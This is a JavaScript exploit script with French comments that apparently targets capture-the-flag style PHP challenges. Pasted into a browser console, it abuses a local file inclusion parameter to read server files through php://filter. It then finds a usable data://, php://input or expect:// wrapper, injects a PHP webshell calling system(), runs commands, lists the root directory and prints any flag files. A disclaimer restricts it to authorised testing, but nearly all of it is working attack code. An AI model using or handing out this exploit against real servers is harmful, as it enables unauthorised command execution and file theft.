/*
 * lfi2rce.js — LFI → RCE via wrappers PHP (data:// , expect:// , php://input)
 *
 * Usage : ouvrir la console du navigateur SUR la page cible, coller ce fichier,
 *         puis taper : go()
 *
 * ⚠️  À usage éducatif et de test uniquement, sur des systèmes que vous êtes
 *     explicitement autorisé à tester. L'auteur décline toute responsabilité
 *     en cas d'usage illégal.
 */
(() => {
  // ============ CONFIG ============
  const CFG = {
    endpoint: "/index.php",      // page vulnérable
    param: "language",           // paramètre vulnérable
    traversal: "../".repeat(8),  // profondeur de remontée pour les chemins absolus
  };
  // ================================

  // Webshell : les marqueurs sont concaténés côté PHP pour ne jamais apparaître
  // tels quels dans la requête, ce qui permet d'extraire proprement la sortie.
  const PHP = `<?php echo "__O"."UT__"; system($_GET["c"]." 2>&1"); echo "__E"."ND__"; ?>`;
  const q = v => `${CFG.endpoint}?${CFG.param}=${encodeURIComponent(v)}`;
  const raw = v => `${CFG.endpoint}?${CFG.param}=${v}`; // sans ré-encodage (pour les wrappers)
  const get = async url => (await fetch(url)).text();
  const b64decode = b =>
    new TextDecoder().decode(Uint8Array.from(atob(b), c => c.charCodeAt(0)));
  const extract = html => {
    const m = html.match(/__OUT__([\s\S]*?)__END__/);
    return m ? m[1].trim() : null;
  };

  // ---------- Panneau d'affichage ----------
  document.getElementById("lfi-box")?.remove();
  const box = document.createElement("div");
  box.id = "lfi-box";
  Object.assign(box.style, {
    position: "fixed", top: "10px", right: "10px", width: "55vw", maxHeight: "90vh",
    overflow: "auto", background: "#0d1117", color: "#c9d1d9", font: "12px/1.4 monospace",
    padding: "12px", zIndex: 999999, border: "1px solid #30363d", borderRadius: "8px",
    whiteSpace: "pre-wrap", boxShadow: "0 8px 24px rgba(0,0,0,.5)",
  });
  box.title = "Double-clic pour fermer";
  box.ondblclick = () => box.remove();
  document.body.appendChild(box);

  const show = (title, text = "", color = "#58a6ff") => {
    const h = document.createElement("div");
    h.style.cssText = `color:${color};font-weight:bold;margin-top:10px`;
    h.textContent = title;
    const body = document.createElement("div");
    body.textContent = text; // textContent : la sortie n'est jamais interprétée comme du HTML
    box.append(h, body);
    box.scrollTop = box.scrollHeight;
    console.log(`%c${title}`, `color:${color};font-weight:bold`, text ? "\n" + text : "");
  };
  const ok = t => show("[+] " + t, "", "#3fb950");
  const ko = t => show("[-] " + t, "", "#f85149");

  // ---------- Lecture de fichier via php://filter ----------
  const readFile = async path => {
    const html = await get(raw("php://filter/read=convert.base64-encode/resource=" + encodeURIComponent(path)));
    const b64 = (html.match(/[A-Za-z0-9+/]{20,}={0,2}/g) || []).sort((a, b) => b.length - a.length)[0];
    if (!b64) return null;
    try { return b64decode(b64); } catch { return null; }
  };

  // ---------- Détection automatique du wrapper RCE utilisable ----------
  let exec = null; // exec(cmd) -> html contenant __OUT__<sortie>__END__
  const pickWrapper = async () => {
    const data = "data://text/plain;base64," + encodeURIComponent(btoa(PHP));

    // 1) data://  (nécessite allow_url_include = On)
    let html = await get(raw(data) + "&c=id");
    if (html.includes("__OUT__")) {
      exec = c => get(raw(data) + "&c=" + encodeURIComponent(c));
      return "data://";
    }

    // 2) php://input  (POST, nécessite allow_url_include = On)
    const post = c =>
      fetch(raw("php://input") + "&c=" + encodeURIComponent(c), { method: "POST", body: PHP })
        .then(r => r.text());
    html = await post("id");
    if (html.includes("__OUT__")) {
      exec = post;
      return "php://input";
    }

    // 3) expect://  (nécessite l'extension expect). On encadre la commande
    //    avec echo pour retrouver les mêmes marqueurs.
    const wrap = c => "expect://" + encodeURIComponent(`echo __OUT__; ${c} 2>&1; echo __END__`);
    html = await get(raw(wrap("id")));
    if (html.includes("__OUT__")) {
      exec = c => get(raw(wrap(c)));
      return "expect://";
    }

    return null;
  };

  // ---------- API exposée ----------
  window.run = async cmd => {
    if (!exec) { ko("Aucun wrapper détecté : lance go() d'abord."); return null; }
    const out = extract(await exec(cmd));
    show("$ " + cmd, out ?? "(pas de sortie)", "#d29922");
    return out;
  };

  window.lfi = async (path, filter) => {
    const t = await readFile(path);
    if (!t) { ko("Lecture impossible : " + path); return null; }
    show("lfi " + path, filter ? t.split("\n").filter(l => filter.test(l)).join("\n") : t);
    return t;
  };

  window.clearBox = () => document.getElementById("lfi-box")?.remove();

  // ---------- Séquence automatique ----------
  window.go = async () => {
    show("=== 1. php.ini ===");
    let ini, path;
    search:
    for (const v of ["8.3", "8.2", "8.1", "8.0", "7.4", "7.3", "7.2"])
      for (const s of ["apache2", "fpm", "cli"]) {
        const p = CFG.traversal + `etc/php/${v}/${s}/php.ini`;
        const t = await readFile(p);
        if (t?.includes("[PHP]")) { ini = t; path = p; break search; }
      }
    if (ini) {
      ok(path);
      const keys = /^(allow_url|extension=expect|disable_functions|open_basedir)/;
      show("Config", ini.split("\n").filter(l => keys.test(l)).join("\n"));
    } else {
      ko("php.ini introuvable (on tente quand même la RCE)");
    }

    show("=== 2. Wrapper RCE ===");
    const w = await pickWrapper();
    if (!w) return ko("Aucun wrapper exploitable (data/input/expect). allow_url_include est peut-être Off.");
    ok("Wrapper : " + w);
    show("$ id", extract(await exec("id")));

    show("=== 3. Contenu de / ===");
    show("$ ls -la /", extract(await exec("ls -la /")));

    show("=== 4. Flag ===");
    const names = (extract(await exec("ls -1 /")) || "")
      .split("\n").map(s => s.trim()).filter(n => /flag|\.txt$/i.test(n));
    if (!names.length) return ko("Pas de flag évident, voir la liste de l'étape 3");
    for (const f of names) show("$ cat /" + f, extract(await exec(`cat "/${f}"`)) || "(vide)", "#d29922");
    ok("Terminé");
  };

  console.log(
    "%clfi2rce chargé → tape go()  |  run(cmd), lfi(path, /regex/), clearBox()",
    "color:#3fb950;font-weight:bold"
  );
})();
